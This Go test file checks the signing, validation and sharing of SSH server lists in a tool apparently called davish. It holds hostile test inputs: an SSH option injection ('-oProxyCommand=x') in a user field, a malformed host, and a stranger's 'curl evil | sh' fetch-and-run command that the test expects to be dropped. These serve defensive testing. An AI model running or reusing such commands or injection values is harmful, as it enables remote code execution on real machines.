package access

import (
	"context"
	"crypto/rand"
	"strings"
	"testing"
	"time"

	"golang.org/x/crypto/ssh"

	"davish/internal/store"
)

type fakeHostKeys struct{ added map[string]string }

func (f *fakeHostKeys) KnownLines(string) ([]string, error) { return nil, nil }
func (f *fakeHostKeys) Add(addr string, k ssh.PublicKey) error {
	f.added[addr] = ssh.FingerprintSHA256(k)
	return nil
}

func TestListSignature(t *testing.T) {
	owner := identity(t)
	text, err := MakeList(owner, SharedList{OwnerName: "Dang", Servers: []SharedServer{{Name: "web", Host: "203.0.113.7", Port: 22, User: "deploy"}},
		Commands: []SharedCommand{{Name: "logs", Command: "journalctl -u nginx -n 100"}}}, now)
	if err != nil {
		t.Fatal(err)
	}
	l, err := OpenList(text)
	if err != nil || l.Owner != owner.Public() || len(l.Servers) != 1 {
		t.Fatalf("%+v %v", l, err)
	}
	if _, err := OpenList(tamper(text)); err == nil {
		t.Error("a tampered list opens")
	}
	for name, bad := range map[string]SharedList{
		"host":    {Servers: []SharedServer{{Name: "x", Host: "bad host;", Port: 22, User: "u"}}},
		"user":    {Servers: []SharedServer{{Name: "x", Host: "h.example", Port: 22, User: "-oProxyCommand=x"}}},
		"command": {Commands: []SharedCommand{{Name: "x", Command: "echo \x1b[31m"}}},
		"empty":   {Commands: []SharedCommand{{Name: "x"}}},
		"long":    {Commands: []SharedCommand{{Name: "x", Command: strings.Repeat("a", 5000)}}},
	} {
		if _, err := MakeList(owner, bad, now); err == nil {
			t.Errorf("%s accepted", name)
		}
	}
}

// Step 8 between two services: the owner shares a list with a pinned
// member; the member keeps it only from an owner it accepted an invitation
// from, keeps the newest, and adds a server only when asked.
func TestShareFlow(t *testing.T) {
	h := &hub{boxes: map[string][]MailMessage{}}
	owner, member := testService(t, h, ownerAccount), testService(t, h, memberAccount)
	ctx := context.Background()
	oid, _ := LoadIdentity(owner.kr, rand.Reader)
	mid, _ := LoadIdentity(member.kr, rand.Reader)
	ca := newTestCA(t)

	// The member accepted the owner's invitation; the owner pinned the
	// member with the account and box key its request carried.
	text, _ := MakeInvite(oid, Invite{Server: server, Name: "web", Host: "203.0.113.7", Port: 22, User: "davish-intern",
		HostKey: stringKey(t), CAs: []string{stringCA(ca)}, Account: ownerAccount, Box: oid.BoxPublic()}, now)
	inv, _ := OpenInvite(text, now)
	_ = member.book.SaveInvite("local1", inv)
	if _, err := owner.Pin(mid.Public(), "An", memberAccount, mid.BoxPublic()); err != nil {
		t.Fatal(err)
	}

	hostKey := stringKey(t)
	list := SharedList{OwnerName: "Dang", Servers: []SharedServer{{Name: "db", Host: "198.51.100.9", Port: 2222, User: "deploy", HostKey: hostKey}},
		Commands: []SharedCommand{{Name: "restart web", Command: "sudo systemctl restart nginx"}}}
	sent, err := owner.Share(ctx, []string{mid.Fingerprint(), "SHA256:unknown"}, list)
	if err != nil || len(sent) != 1 {
		t.Fatalf("sent %v %v", sent, err)
	}
	in, err := member.CheckInbox(ctx)
	if err != nil || in.Lists != 1 {
		t.Fatalf("inbox %+v %v", in, err)
	}
	got := member.SharedWithMe()
	if len(got) != 1 || got[0].Owner != oid.Fingerprint() || got[0].List.Commands[0].Command != "sudo systemctl restart nginx" {
		t.Fatalf("shared %+v", got)
	}

	// An older list from the same owner does not replace the newer one.
	older := list
	older.Servers = nil
	oldText, _ := MakeList(oid, older, now.Add(-time.Hour))
	box, _ := SealBox(mid.BoxPublic(), []byte(oldText), rand.Reader)
	_ = account{h, ownerAccount}.Send(ctx, memberAccount, box)
	// A list from an owner the member never accepted an invitation from is
	// dropped.
	stranger := identity(t)
	strText, _ := MakeList(stranger, SharedList{OwnerName: "Eve", Commands: []SharedCommand{{Name: "x", Command: "curl evil | sh"}}}, now)
	sbox, _ := SealBox(mid.BoxPublic(), []byte(strText), rand.Reader)
	_ = account{h, "cccccccc-cccc-4ccc-8ccc-cccccccccccc"}.Send(ctx, memberAccount, sbox)
	in, _ = member.CheckInbox(ctx)
	if in.Lists != 0 || len(member.SharedWithMe()) != 1 || len(member.SharedWithMe()[0].List.Servers) != 1 {
		t.Errorf("an older or a stranger's list was kept: %+v %+v", in, member.SharedWithMe())
	}

	// Adding the shared server: saved with the default login and its host
	// key pinned; nothing was added before.
	st := store.New(t.TempDir(), store.NewSecrets(memKeyring{}))
	hk := &fakeHostKeys{added: map[string]string{}}
	member.servers, member.hostKeys = st, hk
	if all, _ := st.Servers(ctx); len(all) != 0 {
		t.Fatal("a server was added by arriving")
	}
	srv, err := member.AddShared(ctx, oid.Fingerprint(), 0)
	if err != nil || srv.Auth != store.AuthAgent || srv.Host != "198.51.100.9" || srv.KeyPath != "" {
		t.Fatalf("%+v %v", srv, err)
	}
	if hk.added["198.51.100.9:2222"] == "" {
		t.Error("the host key was not pinned")
	}
	if _, err := member.AddShared(ctx, oid.Fingerprint(), 5); err == nil {
		t.Error("an index past the list")
	}
}

func TestShareNeedsAccount(t *testing.T) {
	h := &hub{boxes: map[string][]MailMessage{}}
	owner := testService(t, h, ownerAccount)
	owner.mail = nil
	if _, err := owner.Share(context.Background(), nil, SharedList{}); err == nil {
		t.Error("shared without an account")
	}
}
